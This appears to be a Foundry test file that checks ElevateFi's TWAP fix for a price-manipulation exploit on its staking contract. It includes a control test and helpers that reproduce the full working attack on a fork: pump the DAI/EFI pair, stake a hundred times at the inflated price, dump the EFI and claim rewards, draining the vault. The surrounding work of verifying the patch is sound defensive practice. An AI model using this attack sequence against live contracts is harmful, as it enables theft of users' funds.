// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the ElevateFi (May 2026) spot-price staking exploit.
//
// The fix (patch/fix.diff) is the one ElevateFi shipped in the staking implementation it upgraded
// to 6.7 hours after the attack (0x2dd17235017c3aafa0e212787aabd295a30ade19): getPriceUSD() returns
// a stored TWAP price (_twapPriceUSD) instead of the DAI/EFI pair's live reserves; rebase() refreshes
// it from the pair's cumulative price only after a full period and within a max change per update;
// the admin seeds it with setTwap(). The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/Staking_Implementation.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-05-ElevateFi_exp --match-path test/ElevateFi_patch.sol -vv

address constant ATTACKER = 0x7abD3f84E28f49f8F3d64Fa21981fA36E4Fb37f0;
address constant ELEVATE_STAKING_PROXY = 0x816EC92012e61269dcFe72188fe6d2352dEFCe74;
address constant STAKING_IMPL = 0xcDdc83A34FC9A7B9e6b1dF7c14B585cf73283174; // vulnerable implementation
address constant EFI = 0xae840dEab9916d80FADF42E218119a6051468169;
address constant DAI = 0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063;
address constant DAI_EFI_PAIR = 0xAec86dc2a08CD7cF8d90eE71d0E4864F25BA497B;
// DEFAULT_ADMIN_ROLE holder (RoleGranted on the proxy; it sent the real setTwap tx 0x380c92c9…).
address constant STAKING_ADMIN = 0xE7c458d02d21AE71D59Ed1D1BA85f3908AC8FaB8;

interface IElevateStakingPatched {
    function rebase() external;
    function stakeEFI(uint8 packageId) external;
    function viewStakeRewards(address user) external view returns (uint256 totalUsd);
    function claimStakeRewards(uint256 usdAmount) external returns (uint256 paidEfi, uint256 burnedEfi);
    function getPriceUSD() external view returns (uint256);
    function userStakedUsd(address user) external view returns (uint256);
    function epochNumber() external view returns (uint256);
    function hasRole(bytes32 role, address account) external view returns (bool);
    // added by the fix
    function setTwap(uint256 seedPriceUSD, uint32 period, uint16 maxChangeBps) external;
}

IElevateStakingPatched constant STAKING = IElevateStakingPatched(ELEVATE_STAKING_PROXY);

contract ElevateFiPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xcddc83a34fc9a7b9e6b1df7c14b585cf73283174.hex";

    // The values ElevateFi passed to setTwap() 43 blocks after the upgrade (tx 0x380c92c9…):
    // seed $2.75, 600 s averaging period, 25% max change per update.
    uint256 constant SEED_PRICE = 2.75e18;
    uint32 constant TWAP_PERIOD = 600;
    uint16 constant TWAP_MAX_CHANGE_BPS = 2500;

    uint256 constant PACKAGE7_USD = 25_000e18;

    function setUp() public {
        // Same fork block / roll / warp as test/ElevateFi_exp.sol.
        vm.createSelectFork("http://127.0.0.1:8549", 87_132_216);
        vm.roll(87_132_217);
        vm.warp(1_779_221_088);
        vm.label(ATTACKER, "Attacker EOA");
        vm.label(ELEVATE_STAKING_PROXY, "ElevateFi staking proxy");
        vm.label(STAKING_IMPL, "Staking_Implementation");
        vm.label(EFI, "EFI");
        vm.label(DAI, "DAI");
        vm.label(DAI_EFI_PAIR, "DAI/EFI pair");
    }

    // ---- patch helpers ---------------------------------------------------------------------------

    function _applyPatch() internal {
        vm.etch(STAKING_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// What ElevateFi did right after the upgrade: the admin seeds the TWAP.
    function _seedTwap() internal {
        // The offline fork snapshot only holds the storage slots the original PoC read, and the PoC
        // never read the admin's role bit. Write back _roles[DEFAULT_ADMIN_ROLE].hasRole[admin]
        // (AccessControl._roles is slot 0) -- the admin holds this role on-chain (RoleGranted) and
        // used it for the real setTwap call.
        bytes32 roleData = keccak256(abi.encode(bytes32(0), uint256(0)));
        vm.store(ELEVATE_STAKING_PROXY, keccak256(abi.encode(STAKING_ADMIN, roleData)), bytes32(uint256(1)));
        assertTrue(STAKING.hasRole(bytes32(0), STAKING_ADMIN), "admin role");

        vm.prank(STAKING_ADMIN);
        STAKING.setTwap(SEED_PRICE, TWAP_PERIOD, TWAP_MAX_CHANGE_BPS);
        assertEq(STAKING.getPriceUSD(), SEED_PRICE, "TWAP seeded");
    }

    // ---- the attack, copied from test/ElevateFi_exp.sol ------------------------------------------

    function _pump() internal {
        deal(DAI, ATTACKER, 1_360_000 ether);
        vm.startPrank(ATTACKER, ATTACKER);
        buyEfiWithAllDai();
        vm.stopPrank();
    }

    function _unwindAndClaim() internal returns (uint256 rewards) {
        vm.startPrank(ATTACKER, ATTACKER);
        sellRemainingEfi();
        vm.stopPrank();

        vm.roll(87_132_251);
        vm.warp(1_779_221_148);
        vm.startPrank(ATTACKER, ATTACKER);
        STAKING.rebase();
        rewards = STAKING.viewStakeRewards(ATTACKER);
        if (rewards > 0) STAKING.claimStakeRewards(rewards);
        vm.stopPrank();
    }

    function spotPrice() internal view returns (uint256) {
        (uint256 reserveDai, uint256 reserveEfi) = daiEfiReserves(IUniswapV2Pair(DAI_EFI_PAIR));
        return reserveDai * 1e18 / reserveEfi;
    }

    // ---- tests -----------------------------------------------------------------------------------

    /// Control: the unpatched implementation pays the attacker ~6,264.86 EFI out of the vault.
    function test_vulnerable_exploitDrainsVault() public {
        uint256 efiBefore = IERC20(EFI).balanceOf(ATTACKER);
        _pump();
        emit log_named_decimal_uint("vulnerable: getPriceUSD() after pump (DAI/EFI)", STAKING.getPriceUSD(), 18);

        vm.startPrank(ATTACKER, ATTACKER);
        for (uint256 i = 0; i < 100; ++i) {
            STAKING.stakeEFI(7);
        }
        vm.stopPrank();
        emit log_named_decimal_uint("vulnerable: USD staked for the attacker", STAKING.userStakedUsd(ATTACKER), 18);

        vm.startPrank(ATTACKER, ATTACKER);
        sellRemainingEfi();
        vm.stopPrank();

        // the PoC's claim leg: next epoch, claim (vault balance measured right before it, as in the PoC)
        uint256 vaultBefore = IERC20(EFI).balanceOf(ELEVATE_STAKING_PROXY);
        vm.roll(87_132_251);
        vm.warp(1_779_221_148);
        vm.startPrank(ATTACKER, ATTACKER);
        STAKING.rebase();
        uint256 rewards = STAKING.viewStakeRewards(ATTACKER);
        STAKING.claimStakeRewards(rewards);
        vm.stopPrank();

        uint256 profit = IERC20(EFI).balanceOf(ATTACKER) - efiBefore;
        uint256 vaultLoss = vaultBefore - IERC20(EFI).balanceOf(ELEVATE_STAKING_PROXY);
        emit log_named_decimal_uint("vulnerable: reward claimed (USD)", rewards, 18);
        emit log_named_decimal_uint("vulnerable: attacker EFI profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: vault EFI paid out", vaultLoss, 18);
        assertGt(profit, 6200 ether, "vulnerable vault should pay out > 6,200 EFI");
        assertEq(vaultLoss, profit, "staking vault paid attacker");
    }

    /// The same attack against the patched implementation, after the admin seeded the TWAP as
    /// ElevateFi did: the pump does not move the price, the first $25,000 package costs ~9,091 EFI
    /// instead of 7.05, and the second stakeEFI(7) reverts because the attacker has no EFI left.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        _seedTwap();
        uint256 efiBefore = IERC20(EFI).balanceOf(ATTACKER);
        uint256 vaultStart = IERC20(EFI).balanceOf(ELEVATE_STAKING_PROXY);

        _pump();
        uint256 attackerEfi = IERC20(EFI).balanceOf(ATTACKER);
        emit log_named_decimal_uint("patched: pair spot price after pump (DAI/EFI)", spotPrice(), 18);
        emit log_named_decimal_uint("patched: getPriceUSD() after pump (DAI/EFI)", STAKING.getPriceUSD(), 18);
        emit log_named_decimal_uint("patched: attacker EFI bought by the pump", attackerEfi, 18);
        assertGt(spotPrice(), 3000e18, "the pump still moves the pair");
        assertEq(STAKING.getPriceUSD(), SEED_PRICE, "but not the staking price");

        // stakeEFI(7) #1: priced at the TWAP
        vm.prank(ATTACKER, ATTACKER);
        STAKING.stakeEFI(7);
        uint256 cost = attackerEfi - IERC20(EFI).balanceOf(ATTACKER);
        emit log_named_decimal_uint("patched: EFI burned for one $25,000 package", cost, 18);
        assertEq(cost, (PACKAGE7_USD * 1e18 + SEED_PRICE - 1) / SEED_PRICE, "package priced at the TWAP");
        assertGt(cost, 9000 ether, "a $25,000 package costs ~9,091 EFI, not 7.05");

        // stakeEFI(7) #2 of the attack's 100: the attacker cannot pay for it
        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert();
        STAKING.stakeEFI(7);
        assertEq(STAKING.userStakedUsd(ATTACKER), PACKAGE7_USD, "only one package, fully paid");

        // Even finishing the attack with that one honestly-priced package: unwind, next epoch, claim.
        uint256 rewards = _unwindAndClaim();
        uint256 attackerEfiGain = IERC20(EFI).balanceOf(ATTACKER) - efiBefore;
        uint256 vaultEnd = IERC20(EFI).balanceOf(ELEVATE_STAKING_PROXY);
        emit log_named_decimal_uint("patched: reward claimed (USD)", rewards, 18);
        emit log_named_decimal_uint("patched: attacker EFI after claim", attackerEfiGain, 18);
        emit log_named_decimal_uint("patched: vault EFI start", vaultStart, 18);
        emit log_named_decimal_uint("patched: vault EFI end", vaultEnd, 18);
        assertEq(rewards, PACKAGE7_USD * 10_000 / 1_000_000, "one package, one epoch: $250");
        assertLt(attackerEfiGain, 100 ether, "no 6,264 EFI payout");
        assertGe(vaultEnd, vaultStart, "the vault is not drained (it holds the 9,091 EFI principal)");
    }

    /// The state the Playground replays: patched code, no setTwap() yet. The price is not taken
    /// from the pumped reserves either; stakeEFI() refuses to price the package.
    function test_patched_unseededTwapRefusesToPrice() public {
        _applyPatch();
        uint256 vaultStart = IERC20(EFI).balanceOf(ELEVATE_STAKING_PROXY);
        _pump();
        assertEq(STAKING.getPriceUSD(), 0, "no TWAP seeded");
        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert(bytes("bad price"));
        STAKING.stakeEFI(7);
        assertEq(STAKING.userStakedUsd(ATTACKER), 0, "nothing staked");
        assertEq(IERC20(EFI).balanceOf(ELEVATE_STAKING_PROXY), vaultStart, "vault untouched");
    }

    /// Honest user flow on the patched code: stake at the TWAP price; after the averaging period the
    /// next rebase() moves the TWAP to the pair's real average price; the epoch reward is claimable.
    /// (Package 7 is the tier the fork snapshot holds the config for; the others read as unset.)
    function test_patched_stakeTwapUpdateAndClaim() public {
        _applyPatch();
        _seedTwap();
        address alice = makeAddr("alice");
        deal(EFI, alice, 10_000 ether);

        uint256 spot = spotPrice();
        vm.prank(alice, alice);
        STAKING.stakeEFI(7); // $25,000 package
        uint256 cost = 10_000 ether - IERC20(EFI).balanceOf(alice);
        emit log_named_decimal_uint("honest: EFI paid for a $25,000 package at the $2.75 seed", cost, 18);
        assertEq(cost, (PACKAGE7_USD * 1e18 + SEED_PRICE - 1) / SEED_PRICE, "priced at the TWAP");
        assertEq(STAKING.userStakedUsd(alice), PACKAGE7_USD);

        // Next epoch, more than one TWAP period later: rebase() refreshes the TWAP.
        uint256 epochBefore = STAKING.epochNumber();
        vm.roll(87_132_251);
        vm.warp(1_779_221_088 + TWAP_PERIOD + 60);
        STAKING.rebase();
        uint256 twap = STAKING.getPriceUSD();
        emit log_named_decimal_uint("honest: pair spot price (DAI/EFI)", spot, 18);
        emit log_named_decimal_uint("honest: TWAP after one period (DAI/EFI)", twap, 18);
        assertEq(STAKING.epochNumber(), epochBefore + 1, "epoch advanced");
        assertApproxEqRel(twap, spot, 0.001e18, "TWAP follows the unmanipulated pair price");

        uint256 rewards = STAKING.viewStakeRewards(alice);
        assertEq(rewards, PACKAGE7_USD * 10_000 / 1_000_000, "one epoch at 1%: $250");
        uint256 efiBefore = IERC20(EFI).balanceOf(alice);
        vm.prank(alice, alice);
        (uint256 paidEfi,) = STAKING.claimStakeRewards(rewards);
        emit log_named_decimal_uint("honest: reward paid (EFI)", paidEfi, 18);
        assertEq(paidEfi, rewards * 1e18 / twap, "reward paid at the TWAP price");
        assertEq(IERC20(EFI).balanceOf(alice) - efiBefore, paidEfi);
    }

    /// The max-change clamp: a pump held for a whole TWAP period still cannot move the price.
    function test_patched_sustainedPumpRejectedByClamp() public {
        _applyPatch();
        _seedTwap();
        _pump(); // ~3,545 DAI/EFI spot
        vm.warp(1_779_221_088 + TWAP_PERIOD + 1);
        STAKING.rebase();
        emit log_named_decimal_uint("clamp: pair spot after a 601 s pump (DAI/EFI)", spotPrice(), 18);
        emit log_named_decimal_uint("clamp: getPriceUSD()", STAKING.getPriceUSD(), 18);
        assertEq(STAKING.getPriceUSD(), SEED_PRICE, "outlier TWAP (> +25%) ignored");
    }

    // ---- swap helpers, verbatim from test/ElevateFi_exp.sol --------------------------------------

    function buyEfiWithAllDai() private {
        IUniswapV2Pair pair = IUniswapV2Pair(DAI_EFI_PAIR);
        uint256 daiIn = IERC20(DAI).balanceOf(ATTACKER);

        IERC20(DAI).transfer(DAI_EFI_PAIR, daiIn);
        (uint256 reserveDai, uint256 reserveEfi) = daiEfiReserves(pair);
        uint256 efiOut = getAmountOut(daiIn, reserveDai, reserveEfi);
        pair.swap(0, efiOut, ATTACKER, "");
    }

    function sellRemainingEfi() private {
        IUniswapV2Pair pair = IUniswapV2Pair(DAI_EFI_PAIR);
        uint256 pairEfiBefore = IERC20(EFI).balanceOf(DAI_EFI_PAIR);

        IERC20(EFI).transfer(DAI_EFI_PAIR, IERC20(EFI).balanceOf(ATTACKER));
        uint256 netEfiIn = IERC20(EFI).balanceOf(DAI_EFI_PAIR) - pairEfiBefore;
        (uint256 reserveDai, uint256 reserveEfi) = daiEfiReserves(pair);
        uint256 daiOut = getAmountOut(netEfiIn, reserveEfi, reserveDai);
        pair.swap(daiOut, 0, ATTACKER, "");
    }

    function daiEfiReserves(IUniswapV2Pair pair) private view returns (uint256 reserveDai, uint256 reserveEfi) {
        (uint112 reserve0, uint112 reserve1,) = pair.getReserves();
        if (pair.token0() == DAI) {
            return (uint256(reserve0), uint256(reserve1));
        }
        return (uint256(reserve1), uint256(reserve0));
    }

    function getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) private pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 997;
        return (amountInWithFee * reserveOut) / ((reserveIn * 1000) + amountInWithFee);
    }
}
